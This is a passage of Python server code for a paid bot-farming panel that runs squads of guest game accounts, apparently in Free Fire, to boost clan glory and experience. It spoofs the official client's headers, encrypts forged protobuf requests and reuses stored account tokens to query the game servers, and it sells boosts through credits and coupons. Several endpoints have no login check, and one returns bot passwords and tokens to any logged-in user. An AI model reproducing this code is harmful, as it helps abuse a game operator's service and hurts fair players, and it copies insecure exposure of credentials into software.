            paused = bool(live.get("is_paused") or st == "PAUSED")
            am = int(live.get("active_matches", 0) or 0)
            mp = int(live.get("matches_played", live.get("matches", 0)) or 0)
            gx = int(live.get("gained_exp", 0) or 0)
            in_guild = (gid in member_glory_map) or (auid in member_glory_map)
            mg = int(member_glory_map.get(gid) or member_glory_map.get(auid) or 0)
            img = int(init_member_glory_map.get(gid) or init_member_glory_map.get(auid) or 0)
            mg_gain = max(0, mg - img) if img > 0 else mg
            group_member_glory += mg
            group_member_gained += mg_gain
            if not paused and any(k in st for k in ("ONLINE", "IN_MATCH", "SEARCHING", "IN_TEAM", "JOINING", "CONNECTING")):
                alive += 1
            active_list.append(am)
            played_list.append(mp)
            total_exp_gained += gx
            bots_live.append({
                "uid": str(live.get("uid") or gid),
                "auth_uid": auid,
                "nickname": live.get("nickname") or a.get("nickname") or f"DT40_{auid[-4:]}",
                "status": st,
                "is_paused": paused,
                "active_matches": am,
                "matches_played": mp,
                "level": int(live.get("level") or a.get("level") or 2),
                "exp": int(live.get("exp") or a.get("exp") or 48),
                "gained_exp": gx,
                "clan_glory": mg,
                "gained_glory": mg_gain,
                "in_guild": in_guild,
                "last_match_time": live.get("last_match_time") or "Ready",
            })

        # 4 bots share 1 squad match -> deduplicate squad active/done counts using max across squad bots
        active_matches = max(active_list) if active_list else 0
        matches_played = max(played_list) if played_list else 0

        cur_t = int(c_data.get("total_glory", 0) or 0)
        cur_w = int(c_data.get("weekly_glory", 0) or 0)
        init_t = int(ch_rec.get("initial_total_glory") or cur_t or 0)
        init_w = _resolve_weekly_baseline(ch_rec, cur_t, cur_w)
        locked_w = bool(ch_rec.get("weekly_baseline_locked"))
        c_summary = {
            "clan_id": cid,
            "clan_name": c_data.get("clan_name") or f"Guild {cid}",
            "level": int(c_data.get("level", 1) or 1),
            "slogan": str(c_data.get("slogan") or ""),
            "captain_uid": int(c_data.get("captain_uid", 0) or 0),
            "member_count": int(c_data.get("member_count", 0) or 0),
            "capacity": int(c_data.get("capacity", 55) or 55),
            "region": str(c_data.get("region") or reg),
            "total_glory": cur_t,
            "weekly_glory": cur_w,
            "initial_total_glory": init_t,
            "initial_weekly_glory": init_w,
            "weekly_baseline_locked": locked_w,
            "total_gained": max(0, cur_t - init_t) if init_t > 0 else 0,
            "weekly_gained": max(0, cur_w - init_w) if (locked_w or init_w > 0 or (init_t > 0 and cur_t >= init_t)) else 0,
            "history": ch_rec.get("history", [])[-40:],
            "sync_ok": bool(c_data.get("sync_ok", ch_rec.get("last_sync_ok", False))),
            "updated_at": int(c_data.get("updated_at") or ch_rec.get("last_sync_at") or 0),
        }

        squad_gid = str(t.get("group_id") or cid or "default")
        matched_cnt = sum(1 for b in bots_live if b.get("in_guild"))
        t_copy["group_id"] = squad_gid
        t_copy["clan_name"] = c_summary["clan_name"]
        t_copy["clan_info"] = c_summary
        t_copy["group_glory"] = group_member_glory
        t_copy["group_glory_gained"] = group_member_gained
        t_copy["guild_members_matched"] = matched_cnt
        t_copy["bots_live"] = bots_live
        t_copy["alive_bots"] = alive
        t_copy["active_matches"] = active_matches
        t_copy["matches_played"] = matches_played
        t_copy["total_gained_exp"] = total_exp_gained
        t_copy["uptime_seconds"] = max(1, int(now - max(float(t.get("created_at") or bot_state.start_time), bot_state.start_time)))
        enriched.append(t_copy)

    for cid, reg in stale_clans:
        try:
            asyncio.create_task(fetch_clan_info_live(cid, region=reg))
        except Exception:
            pass
    return aiohttp.web.json_response({"ok": True, "teams": enriched, "max_concurrent_matches": br_engine.MAX_CONCURRENT_MATCHES})


async def api_team_delete(request):
    body = await request.json()
    group_id = str(body.get("group_id") or "").strip()
    clan_id = str(body.get("clan_id") or "").strip()
    if not group_id and not clan_id:
        return aiohttp.web.json_response({"ok": False, "error": "group_id or clan_id required"})
    paths = []
    if os.path.exists(TEAMS_DIR):
        for fname in os.listdir(TEAMS_DIR):
            if fname.startswith("group_") and fname.endswith(".json"):
                fp = os.path.join(TEAMS_DIR, fname)
                try:
                    with open(fp, "r", encoding="utf-8") as f:
                        d = json.load(f)
                    tgid = str(d.get("group_id") or d.get("clan_id") or "")
                    tcid = str(d.get("clan_id") or "")
                    if group_id:
                        if tgid == group_id or fname == f"group_{group_id}.json":
                            paths.append(fp)
                    elif clan_id and tcid == clan_id:
                        paths.append(fp)
                except Exception:
                    pass
    for path in paths:
        if os.path.exists(path):
            try:
                with open(path, "r", encoding="utf-8") as f:
                    d = json.load(f)
                del_gid = str(d.get("group_id") or "")
                if del_gid:
                    _team_states.pop(del_gid, None)
                    try:
                        br_engine._team_states.pop(del_gid, None)
                    except Exception:
                        pass
                for a in d.get("accounts", []):
                    u = str(a.get("uid", ""))
                    aid = str(a.get("account_id", ""))
                    for k in {u, aid, bot_state.auth_to_game_id.get(u), bot_state.game_to_auth_id.get(aid)}:
                        if not k:
                            continue
                        try:
                            br_engine.cancel_matches_for_uid(k)
                        except Exception:
                            pass
                        if k in bot_state.account_workers:
                            try:
                                bot_state.account_workers[k].cancel()
                            except Exception:
                                pass
                            bot_state.account_workers.pop(k, None)
                        bot_state.accounts.pop(k, None)
                os.remove(path)
                _invalidate_teams_memo()
            except Exception:
                pass
    return aiohttp.web.json_response({"ok": True, "deleted": len(paths)})


def _restart_team_accounts(t: dict) -> int:
    """Cancel existing workers/matches for a team dict and respawn fresh loops."""
    reg = str(t.get("region") or "BD").upper()
    clan = str(t.get("clan_id") or "")
    gid = str(t.get("group_id") or clan or "default")
    affected = 0
    for a in t.get("accounts", []):
        u = str(a.get("uid") or "")
        aid = str(a.get("account_id") or "")
        pwd = str(a.get("password") or "")
        resolved = bot_state._resolve_uid(u or aid)
        for k in {u, aid, resolved, bot_state.game_to_auth_id.get(resolved)}:
            if not k:
                continue
            try:
                br_engine.cancel_matches_for_uid(k)
            except Exception:
                pass
            if k in bot_state.account_workers:
                try:
                    bot_state.account_workers[k].cancel()
                except Exception:
                    pass
                bot_state.account_workers.pop(k, None)
        if u and pwd:
            task = asyncio.create_task(br_engine.account_loop_guest(
                u, pwd, region_override=reg, clan_override=clan, group_id=gid
            ))
            bot_state.account_workers[u] = task
            bot_state.update_status(resolved, "CONNECTING", 0)
            affected += 1
    bot_state.log(f"[SQUAD] Restarted squad #{gid} ({affected} bots)", "info")
    return affected


async def api_team_action(request):
    try:
        body = await request.json()
        group_id = str(body.get("group_id") or "").strip()
        clan_id = str(body.get("clan_id") or "").strip()
        action = str(body.get("action") or "").strip().lower()
        if action not in ("pause", "resume", "toggle_pause", "restart"):
            return aiohttp.web.json_response({"ok": False, "error": "Invalid action"})
        target_teams = []
        for t in load_all_team_files():
            tgid = str(t.get("group_id") or t.get("clan_id") or "")
            tcid = str(t.get("clan_id") or "")
            if group_id and tgid == group_id:
                target_teams.append(t)
            elif not group_id and clan_id and tcid == clan_id:
                target_teams.append(t)
        if not target_teams:
            return aiohttp.web.json_response({"ok": False, "error": "Squad not found"})

        affected = 0
        for t in target_teams:
            accs = t.get("accounts", [])
            if action in ("pause", "resume", "toggle_pause"):
                if action == "toggle_pause":
                    all_paused = all(
                        bot_state.is_paused(str(a.get("uid") or a.get("account_id") or ""))
                        for a in accs
                    ) if accs else False
                    new_state = not all_paused
                else:
                    new_state = (action == "pause")
                for a in accs:
                    u = str(a.get("uid") or a.get("account_id") or "")
                    if u:
                        bot_state.toggle_pause(u, new_state)
                        affected += 1
            elif action == "restart":
                affected += _restart_team_accounts(t)
        return aiohttp.web.json_response({"ok": True, "affected": affected})
    except Exception as e:
        return aiohttp.web.json_response({"ok": False, "error": str(e)})


# ==================== ADDITIONAL USER & ADMIN APIS ====================
async def api_change_password(request):
    s = _current_user(request)
    if not s:
        return aiohttp.web.json_response({"ok": False, "error": "Not logged in"})
    body = await request.json()
    old_pw = str(body.get("old_password", "")).strip()
    new_pw = str(body.get("new_password", "")).strip()
    if not old_pw or not new_pw:
        return aiohttp.web.json_response({"ok": False, "error": "Password required"})
    if len(new_pw) < 4:
        return aiohttp.web.json_response({"ok": False, "error": "New password too short (min 4)"})
    users = load_users()
    u = users.get(s["username"])
    if not u or u.get("password") != _hash_password(old_pw):
        return aiohttp.web.json_response({"ok": False, "error": "Incorrect current password"})
    u["password"] = _hash_password(new_pw)
    users[s["username"]] = u
    save_users(users)
    return aiohttp.web.json_response({"ok": True})


async def api_squad_info(request):
    s = _current_user(request)
    if not s:
        return aiohttp.web.json_response({"ok": False, "error": "Not logged in"})
    clan_id = str(request.rel_url.query.get("clan_id", "")).strip()
    group_id = str(request.rel_url.query.get("group_id", "")).strip()
    if not clan_id and not group_id:
        return aiohttp.web.json_response({"ok": False, "error": "clan_id or group_id is required"})
    bots = []
    token_cache = _load_token_cache()
    for t in load_all_team_files():
        tgid = str(t.get("group_id") or t.get("clan_id") or "")
        tcid = str(t.get("clan_id") or "")
        if group_id:
            if tgid != group_id:
                continue
        elif clan_id and tcid != clan_id:
            continue
        for a in t.get("accounts", []):
            auth_uid = str(a.get("uid", "")).strip()
            account_id = str(a.get("account_id", "")).strip()
            acc_info = bot_state.get_account(auth_uid) or bot_state.get_account(account_id)
            token = acc_info.get("token") or (token_cache.get(auth_uid) or {}).get("token") or a.get("jwt_token") or a.get("token") or ""
            nickname = acc_info.get("nickname") or a.get("nickname") or f"DT40_{auth_uid[-4:]}"
            bots.append({
                "nickname": nickname,
                "account_id": account_id or auth_uid,
                "auth_uid": auth_uid,
                "password": str(a.get("password", "")),
                "token": token,
                "level": int(acc_info.get("level") or a.get("level") or 2),
                "region": str(acc_info.get("region") or t.get("region") or "BD"),
            })
    return aiohttp.web.json_response({"ok": True, "clan_id": clan_id, "group_id": group_id, "bots": bots})


async def api_history(request):
    s = _current_user(request)
    if not s:
        return aiohttp.web.json_response({"ok": False, "error": "Not logged in"})
    users = load_users()
    u = users.get(s["username"], {})
    guilds = list(u.get("guilds", []))
    guilds.sort(key=lambda g: g.get("at", 0), reverse=True)
    all_teams = load_all_team_files()
    for g in guilds:
        gid = str(g.get("clan_id") or g.get("guild_id", ""))
        g["current_bots"] = sum(len(t["accounts"]) for t in all_teams if str(t["clan_id"]) == gid)
    return aiohttp.web.json_response({"ok": True, "history": guilds})


async def api_notices(request):
    return aiohttp.web.json_response({
        "ok": True,
        "notices": [n for n in load_notices() if n.get("active", True)],
    })


_clan_info_cache: Dict[str, dict] = {}
_CLAN_CACHE_TTL = 8.0
_clan_match_refresh_ts: Dict[str, float] = {}
_CLAN_MATCH_REFRESH_COOLDOWN = 12.0
_clan_history_memo: Optional[dict] = None
_clan_history_memo_time: float = 0.0
_CLAN_HISTORY_MEMO_TTL = 5.0


async def _fast_refresh_clan_for_uid(uid: str):
    try:
        acc = bot_state.get_account(uid)
        cid = str(acc.get("clan_id") or "")
        reg = str(acc.get("region") or "BD").upper()
        if cid and cid.isdigit():
            now = time.time()
            if now - _clan_match_refresh_ts.get(cid, 0.0) < _CLAN_MATCH_REFRESH_COOLDOWN:
                return
            _clan_match_refresh_ts[cid] = now
            await fetch_clan_info_live(cid, region=reg, force=True)
    except Exception:
        pass


bot_state.on_match_complete_cb = _fast_refresh_clan_for_uid


def _load_clan_history() -> dict:
    global _clan_history_memo, _clan_history_memo_time
    now = time.time()
    if _clan_history_memo is not None and (now - _clan_history_memo_time) < _CLAN_HISTORY_MEMO_TTL:
        return _clan_history_memo
    if os.path.exists(CLAN_HISTORY_FILE):
        try:
            with open(CLAN_HISTORY_FILE, "r", encoding="utf-8") as f:
                d = json.load(f)
                if isinstance(d, dict):
                    _clan_history_memo = d
                    _clan_history_memo_time = now
                    return d
        except Exception:
            pass
    return {}


def _save_clan_history(data: dict) -> None:
    global _clan_history_memo, _clan_history_memo_time
    _clan_history_memo = data
    _clan_history_memo_time = time.time()
    try:
        tmp = CLAN_HISTORY_FILE + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(data, f, separators=(",", ":"))
        os.replace(tmp, CLAN_HISTORY_FILE)
    except Exception:
        pass


def _jwt_is_fresh(tok: str, server_time: Any = None, cached_at: Any = None) -> Tuple[bool, str]:
    try:
        parts = str(tok).split(".")
        if len(parts) < 2:
            return False, ""
        p = parts[1] + "=" * ((4 - len(parts[1]) % 4) % 4)
        claims = json.loads(base64.urlsafe_b64decode(p))
        exp = float(claims.get("exp") or 0)
        jreg = str(claims.get("lock_region") or claims.get("noti_region") or "").upper()
        # Note: Windows host clock may differ from Garena server clock by days/weeks.
        # Compute elapsed time relative to server_time/cached_at when available rather than comparing raw exp against local time.time().
        try:
            st = float(server_time or 0)
            ca = float(cached_at or 0)
            if exp and st > 0 and ca > 0:
                est_server_now = st + max(0.0, time.time() - ca)
                if exp < est_server_now + 15:
                    return False, jreg
        except Exception:
            pass
        return True, jreg
    except Exception:
        return True, ""


def _pick_clan_auth_candidates(region: str = "BD") -> List[Tuple[str, str, int]]:
    reg = str(region or "BD").upper()
    default_url = _default_client_url(reg)
    raw_items = []
    for prio, src in enumerate((
        list(bot_state.account_credentials.values()),
        list(bot_state.accounts.values()),
        list(_load_token_cache().values()),
    )):
        for item in src:
            if isinstance(item, dict):
                tok = item.get("token") or item.get("jwt_token")
                if tok:
                    raw_items.append((
                        prio,
                        str(tok),
                        str(item.get("region") or "").upper(),
                        str(item.get("server_url") or ""),
                        item.get("server_time"),
                        item.get("cached_at") or item.get("updated_at"),
                    ))
    for t in load_all_team_files():
        treg = str(t.get("region") or "").upper()
        tcat = t.get("created_at")
        for a in t.get("accounts", []):
            tok = a.get("jwt_token") or a.get("token")
            if tok:
                raw_items.append((
                    3,
                    str(tok),
                    treg,
                    str(a.get("server_url") or ""),
                    a.get("server_time"),
                    tcat,
                ))

    same_region = []
    fallback = []
    seen = set()
    for prio, tok, ireg, isrv, st, ca in raw_items:
        ok, jreg = _jwt_is_fresh(tok, server_time=st, cached_at=ca)
        eff_reg = jreg or ireg or reg
        eff_url = _normalize_server_url(isrv or _default_client_url(eff_reg), eff_reg)
        key = (tok, eff_url)
        if key in seen:
            continue
        seen.add(key)
        entry = (tok, _normalize_server_url(isrv or default_url, reg) if eff_reg == reg else eff_url, int(st) if st and str(st).isdigit() else 0)
        if ok and eff_reg == reg:
            same_region.append(entry)
        elif eff_reg == reg:
            fallback.append(entry)
        elif ok:
            fallback.append(entry)
        else:
            fallback.append(entry)
    return same_region + fallback


def _pick_clan_auth(region: str = "BD") -> Tuple[str, str]:
    cands = _pick_clan_auth_candidates(region)
    if cands:
        return cands[0][0], cands[0][1]
    return "", _default_client_url(region)


def _extract_guild_main_info(raw_bytes: bytes, cid: str, default_region: str) -> Optional[Tuple[Dict[str, Any], Dict[str, int]]]:
    if not raw_bytes or len(raw_bytes) < 10:
        return None
    for off in (0, 64, 48, 32, 16):
        if len(raw_bytes) <= off + 6:
            continue
        chunk = raw_bytes[off:]
        try:
            resp_pb = infoClan_pb2.GuildInfoResponse()
            resp_pb.ParseFromString(chunk)
            gi = resp_pb.guildInfo
            if gi and (gi.clanName or gi.clanId):
                info = {
                    "clan_id": str(gi.clanId or cid),
                    "clan_name": str(gi.clanName or f"Guild {cid}"),
                    "captain_uid": int(gi.captainUid or 0),
                    "level": int(gi.clanLevel or 1),
                    "capacity": int(gi.capacity or 55),
                    "member_count": int(gi.memberNum or 0),
                    "slogan": str(gi.slogan or gi.description or ""),
                    "region": str(gi.region or default_region or "BD"),
                    "honor_points": int(gi.honorPoints or 0),
                    "total_glory": int(gi.totalActivity or 0),
                    "weekly_glory": int(gi.weeklyActivity or 0),
                    "next_reward_at": int(resp_pb.nextRewardAt or 0),
                }
                m_map: Dict[str, int] = {}
                for m in getattr(resp_pb, "members", []) or []:
                    muid = str(getattr(m.basicInfo, "uid", 0) or 0)
                    if muid and muid != "0":
                        m_map[muid] = int(getattr(m, "weeklyActivity", 0) or getattr(m, "contribution", 0) or getattr(m, "totalActivity", 0) or 0)
                return info, m_map
        except Exception:
            pass
    return None


async def fetch_clan_info_live(clan_id: str, region: str = "BD", force: bool = False) -> dict:
    cid = str(clan_id or "").strip()
    if not cid or not cid.isdigit():
        return {"ok": False, "clan_id": cid, "clan_name": f"Guild {cid}"}

    now = time.time()
    cached = _clan_info_cache.get(cid)
    if not force and cached and (now - cached.get("ts", 0)) < _CLAN_CACHE_TTL:
        return cached["data"]

    hist = _load_clan_history()
    ch = hist.setdefault(cid, {
        "initial_total_glory": None,
        "initial_weekly_glory": None,
        "started_at": now,
        "history": [],
        "last_info": {},
    })

    info_res: Dict[str, Any] = {}
    member_glory_map: Dict[str, int] = {}
    sync_ok = False
    cands = _pick_clan_auth_candidates(region)
    if cands:
        try:
            req_msg = infoClan_pb2.GuildReq()
            req_msg.guildId = int(cid)
            req_msg.garena = 1
            payload = AES.new(AES_KEY, AES.MODE_CBC, AES_IV).encrypt(pad(req_msg.SerializeToString(), AES.block_size))
            hc = _get_app_http_client()
            if True:
                for tok, base_url, srv_t in cands[:4]:
                    hdrs = {
                        "User-Agent": "UnityPlayer/2018.4.12f1 (UnityWebRequest/1.0, libcurl/8.5.0-DEV)",
                        "Accept": "*/*",
                        "Accept-Encoding": "deflate, gzip",
                        "Authorization": f"Bearer {tok}",
                        "Content-Type": "application/x-www-form-urlencoded",
                        "X-GA": "v1 1",
                        "X-GA-SV": str(srv_t if srv_t > 0 else int(now)),
                        "ReleaseVersion": "OB55",
                        "X-Unity-Version": "2018.4.12f1",
                        "Host": base_url.replace("https://", "").replace("http://", "").split("/")[0],
                    }
                    try:
                        r = await hc.post(f"{base_url}/GetClanMainPageInfo", headers=hdrs, content=payload)
                        if r.status_code == 200 and r.content and len(r.content) >= 10:
                            parsed = _extract_guild_main_info(r.content, cid, region)
                            if parsed:
                                info_res, m_map = parsed
                                member_glory_map.update(m_map)
                                sync_ok = True
                        try:
                            rm = await hc.post(f"{base_url}/GetClanMembers", headers=hdrs, content=payload)
                            if rm.status_code == 200 and rm.content and len(rm.content) >= 6:
                                extracted = _extract_member_glory(rm.content)
                                if extracted:
                                    member_glory_map.update(extracted)
                                    sync_ok = True
                        except Exception:
                            pass
                        if sync_ok:
                            break
                    except Exception:
                        continue
        except Exception:
            pass

    if sync_ok:
        ch["last_sync_ok"] = True
        ch["last_sync_at"] = int(now)

    if not info_res:
        info_res = dict(ch.get("last_info") or {})
        info_res.setdefault("clan_id", cid)
        info_res.setdefault("clan_name", f"Guild {cid}")
        info_res.setdefault("captain_uid", 0)
        info_res.setdefault("level", 1)
        info_res.setdefault("capacity", 55)
        info_res.setdefault("member_count", 0)
        info_res.setdefault("slogan", "")
        info_res.setdefault("region", str(region or "BD").upper())
        info_res.setdefault("honor_points", 0)
        info_res.setdefault("total_glory", 0)
        info_res.setdefault("weekly_glory", 0)
        info_res.setdefault("next_reward_at", 0)

    cur_t = int(info_res.get("total_glory", 0) or 0)
    cur_w = int(info_res.get("weekly_glory", 0) or 0)

    if sync_ok and (cur_t > 0 or cur_w > 0):
        if (not ch.get("initial_total_glory")) and cur_t > 0:
            ch["initial_total_glory"] = cur_t
        prev_init_w = int(ch.get("initial_weekly_glory") or 0)
        if not ch.get("weekly_baseline_locked"):
            resolved_w = _resolve_weekly_baseline(ch, cur_t, cur_w)
            ch["initial_weekly_glory"] = resolved_w
            ch["weekly_baseline_locked"] = True
        elif cur_w > 0 and prev_init_w > 0 and cur_w < prev_init_w:
            # Weekly glory rolled over (new week reset)
            ch["initial_weekly_glory"] = cur_w

    init_t = int(ch.get("initial_total_glory") or 0)
    init_w = _resolve_weekly_baseline(ch, cur_t, cur_w)
    locked_w = bool(ch.get("weekly_baseline_locked"))
    total_gained = max(0, cur_t - init_t) if init_t > 0 else 0
    weekly_gained = max(0, cur_w - init_w) if (locked_w or init_w > 0 or (init_t > 0 and cur_t >= init_t)) else 0

    pts = list(ch.get("history") or [])
    last_pt = pts[-1] if pts else None
    should_append = (sync_ok or cur_t > 0 or cur_w > 0) and (
        last_pt is None
        or (now - float(last_pt.get("t", 0))) >= 45
        or last_pt.get("weekly_glory") != cur_w
        or last_pt.get("total_glory") != cur_t
    )
    if should_append:
        pts.append({
            "t": int(now),
            "time": datetime.now().strftime("%H:%M"),
            "total_glory": cur_t,
            "weekly_glory": cur_w,
            "weekly_gained": weekly_gained,
            "total_gained": total_gained,
        })
        if len(pts) > 40:
            pts = pts[-40:]
    ch["history"] = pts
    prev_li = ch.get("last_info") or {}
    if sync_ok or not prev_li or (cur_t > 0 or cur_w > 0):
        ch["last_info"] = info_res
    if member_glory_map:
        ch["member_glory"] = member_glory_map
        init_mg = ch.setdefault("initial_member_glory", {})
        for muid, mval in member_glory_map.items():
            if muid not in init_mg or (mval > 0 and init_mg.get(muid, 0) == 0):
                init_mg[muid] = int(mval)
    hist[cid] = ch
    _save_clan_history(hist)

    out = {
        "ok": True,
        **info_res,
        "initial_total_glory": init_t,
        "initial_weekly_glory": init_w,
        "weekly_baseline_locked": locked_w,
        "total_gained": total_gained,
        "weekly_gained": weekly_gained,
        "history": pts,
        "member_glory": ch.get("member_glory", {}),
        "sync_ok": bool(sync_ok or ch.get("last_sync_ok", False)),
        "updated_at": int(ch.get("last_sync_at") or 0),
    }
    _clan_info_cache[cid] = {
        "ts": now if sync_ok else (now - _CLAN_CACHE_TTL + 2.0),
        "data": out,
    }
    return out


async def api_clan_info(request):
    clan_id = str(request.rel_url.query.get("clan_id", "")).strip()
    region = str(request.rel_url.query.get("region", "BD")).strip() or "BD"
    force = request.rel_url.query.get("refresh") in ("1", "true", "yes")
    data = await fetch_clan_info_live(clan_id, region=region, force=force)
    return aiohttp.web.json_response(data)


async def api_clan_reset_baseline(request):
    s = _current_user(request)
    if not s:
        return aiohttp.web.json_response({"ok": False, "error": "Unauthorized"})
    body = await request.json()
    cid = str(body.get("clan_id") or "").strip()
    region = str(body.get("region") or "BD").strip() or "BD"
    if not cid or not cid.isdigit():
        return aiohttp.web.json_response({"ok": False, "error": "Invalid clan_id"})
    live = await fetch_clan_info_live(cid, region=region, force=True)
    hist = _load_clan_history()
    ch = hist.get(cid, {})
    cur_t = int(live.get("total_glory") or (ch.get("last_info") or {}).get("total_glory") or 0)
    cur_w = int(live.get("weekly_glory") or (ch.get("last_info") or {}).get("weekly_glory") or 0)
    ch["initial_total_glory"] = cur_t
    ch["initial_weekly_glory"] = cur_w
    ch["weekly_baseline_locked"] = True
    ch["started_at"] = time.time()
    ch["initial_member_glory"] = {k: int(v) for k, v in (ch.get("member_glory") or {}).items()}
    hist[cid] = ch
    _save_clan_history(hist)
    _clan_info_cache.pop(cid, None)
    data = await fetch_clan_info_live(cid, region=region, force=False)
    return aiohttp.web.json_response(data)


# Admin Panel APIs
async def api_admin_login(request):
    try:
        body = await request.json()
        username = str(body.get("username", "")).strip()
        password = str(body.get("password", "")).strip()
        
        # এখানে চেক করা হচ্ছে আপনার main.py-তে সেট করা ADMIN_USERNAME এবং ADMIN_PASSWORD এর সাথে মিলছে কিনা
        if username == ADMIN_USERNAME and password == ADMIN_PASSWORD:
            tok = _make_session_token()
            _sessions[tok] = {"username": username, "is_admin": True}
            
            resp = aiohttp.web.json_response({"ok": True, "is_admin": True})
            resp.set_cookie("session", tok, max_age=86400 * 7, httponly=True)
            return resp
        else:
            return aiohttp.web.json_response({"ok": False, "error": "Invalid admin username or password"})
    except Exception as e:
        return aiohttp.web.json_response({"ok": False, "error": str(e)})


async def api_admin_create_coupon(request):
    s = _current_user(request)
    if not s or not s.get("is_admin"):
        return aiohttp.web.json_response({"ok": False, "error": "Unauthorized"})
    body = await request.json()
    credits = max(1, int(body.get("credits", 1)))
    count = max(1, min(20, int(body.get("count", 1))))
    coupons = load_coupons()
    codes = []
    now_t = time.time()
    for _ in range(count):
        code = "DT40-" + secrets.token_hex(4).upper()
        coupons[code] = {"credits": credits, "created": now_t, "used_by": None}
        codes.append(code)
    save_coupons(coupons)
    return aiohttp.web.json_response({"ok": True, "code": codes[0], "codes": codes, "credits": credits, "count": len(codes)})


async def api_admin_coupons(request):
    s = _current_user(request)
    if not s or not s.get("is_admin"):
        return aiohttp.web.json_response({"ok": False, "error": "Unauthorized"})
    out = [{"code": k, **v} for k, v in load_coupons().items()]
    out.sort(key=lambda x: x.get("created", 0), reverse=True)
    return aiohttp.web.json_response({"ok": True, "coupons": out})


async def api_admin_users(request):
    s = _current_user(request)
    if not s or not s.get("is_admin"):
        return aiohttp.web.json_response({"ok": False, "error": "Unauthorized"})
    out = [
        {"username": k, "credits": v.get("credits", 0), "guilds": v.get("guilds", []), "created": v.get("created", 0)}
        for k, v in load_users().items()
    ]
    out.sort(key=lambda x: x.get("created", 0), reverse=True)
    return aiohttp.web.json_response({"ok": True, "users": out})


async def api_admin_add_credits(request):
    s = _current_user(request)
    if not s or not s.get("is_admin"):
        return aiohttp.web.json_response({"ok": False, "error": "Unauthorized"})
    body = await request.json()
    username = str(body.get("username", "")).strip().lower()
    amount = int(body.get("amount", 0))
    users = load_users()
    if username not in users:
        return aiohttp.web.json_response({"ok": False, "error": "User not found"})
    users[username]["credits"] = users[username].get("credits", 0) + amount
    save_users(users)
    return aiohttp.web.json_response({"ok": True, "new_balance": users[username]["credits"]})


async def api_admin_notices(request):
    s = _current_user(request)
    if not s or not s.get("is_admin"):
        return aiohttp.web.json_response({"ok": False, "error": "Unauthorized"})
    return aiohttp.web.json_response({"ok": True, "notices": load_notices()})


async def api_admin_notice_create(request):
    s = _current_user(request)
    if not s or not s.get("is_admin"):
        return aiohttp.web.json_response({"ok": False, "error": "Unauthorized"})
    body = await request.json()
    title = str(body.get("title", "")).strip()
    msg = str(body.get("message", "")).strip()
    if not title or not msg:
        return aiohttp.web.json_response({"ok": False, "error": "Title and message required"})
    notices = load_notices()
    notices.append({"id": secrets.token_hex(6), "title": title, "message": msg, "active": True, "created": time.time()})
    save_notices(notices)
    return aiohttp.web.json_response({"ok": True})


async def api_admin_notice_dismiss(request):
    s = _current_user(request)
    if not s or not s.get("is_admin"):
        return aiohttp.web.json_response({"ok": False, "error": "Unauthorized"})
    body = await request.json()
    nid = str(body.get("id", "")).strip()
    save_notices([n for n in load_notices() if n.get("id") != nid])
    return aiohttp.web.json_response({"ok": True})


async def api_admin_stats(request):
    s = _current_user(request)
    if not s or not s.get("is_admin"):
        return aiohttp.web.json_response({"ok": False, "error": "Unauthorized"})
    users = load_users()
    coupons = load_coupons()
    total_spent = sum(sum(int(g.get("count", 0) or 0) for g in u.get("guilds", [])) for u in users.values())
    accs = list(bot_state.accounts.values())
    online_bots = sum(
        1 for a in accs
        if not a.get("is_paused")
        and any(k in str(a.get("status", "")).upper() for k in ("ONLINE", "IN_MATCH", "SEARCHING", "IN_TEAM", "JOINING", "CONNECTING"))
    )
    active_matches = sum(int(a.get("active_matches", 0) or 0) for a in accs)
    clan_hist = _load_clan_history()
    live_weekly_glory = sum(int((ch.get("last_info") or {}).get("weekly_glory", 0) or 0) for ch in clan_hist.values())
    return aiohttp.web.json_response({
        "ok": True,
        "total_users": len(users),
        "total_credits": sum(int(u.get("credits", 0)) for u in users.values()),
        "total_spent": total_spent,
        "total_coupons": len(coupons),
        "total_coupon_credits": sum(int(c.get("credits", 0)) for c in coupons.values()),
        "total_glory": live_weekly_glory or _load_glory(),
        "total_matches": bot_state.total_matches,
        "online_bots": online_bots,
        "total_bots": len(accs),
        "active_matches": active_matches,
    })


async def api_admin_coupon_delete(request):
    s = _current_user(request)
    if not s or not s.get("is_admin"):
        return aiohttp.web.json_response({"ok": False, "error": "Unauthorized"})
    body = await request.json()
    mode = str(body.get("mode") or "single").strip().lower()
    code = str(body.get("code") or "").strip().upper()
    coupons = load_coupons()
    removed = 0
    if mode == "used":
        for k in [k for k, v in coupons.items() if v.get("used_by")]:
            del coupons[k]
            removed += 1
    elif code and code in coupons:
        del coupons[code]
        removed = 1
    else:
        return aiohttp.web.json_response({"ok": False, "error": "Coupon not found"})
    save_coupons(coupons)
    return aiohttp.web.json_response({"ok": True, "removed": removed})


async def api_admin_user_action(request):
    s = _current_user(request)
    if not s or not s.get("is_admin"):
        return aiohttp.web.json_response({"ok": False, "error": "Unauthorized"})
    body = await request.json()
    username = str(body.get("username") or "").strip().lower()
    action = str(body.get("action") or "").strip().lower()
    users = load_users()
    if action == "create_user":
        pw = str(body.get("password") or "").strip()
        cr = max(0, int(body.get("credits", 0) or 0))
        if len(username) < 3 or not username.isalnum():
            return aiohttp.web.json_response({"ok": False, "error": "Username must be ≥3 alphanumeric chars"})
        if len(pw) < 4:
            return aiohttp.web.json_response({"ok": False, "error": "Password must be at least 4 characters"})
        if username in users:
            return aiohttp.web.json_response({"ok": False, "error": "Username already exists"})
        users[username] = {"password": _hash_password(pw), "credits": cr, "created": time.time(), "guilds": [], "is_admin": False}
        save_users(users)
        return aiohttp.web.json_response({"ok": True, "username": username, "credits": cr})
    if username not in users:
        return aiohttp.web.json_response({"ok": False, "error": "User not found"})
    if action == "set_credits":
        val = max(0, int(body.get("credits", 0)))
        users[username]["credits"] = val
        save_users(users)
        return aiohttp.web.json_response({"ok": True, "new_balance": val})
    if action == "reset_password":
        pw = str(body.get("password") or "").strip()
        if len(pw) < 4:
            return aiohttp.web.json_response({"ok": False, "error": "Password must be at least 4 characters"})
        users[username]["password"] = _hash_password(pw)
        save_users(users)
        return aiohttp.web.json_response({"ok": True})
    if action == "delete_user":
        if users[username].get("is_admin"):
            return aiohttp.web.json_response({"ok": False, "error": "Cannot delete admin account"})
        del users[username]
        save_users(users)
        return aiohttp.web.json_response({"ok": True})
    return aiohttp.web.json_response({"ok": False, "error": "Invalid user action"})


async def api_admin_squads(request):
    s = _current_user(request)
    if not s or not s.get("is_admin"):
        return aiohttp.web.json_response({"ok": False, "error": "Unauthorized"})
    res = await api_teams(request)
    return res


async def api_admin_settings(request):
    s = _current_user(request)
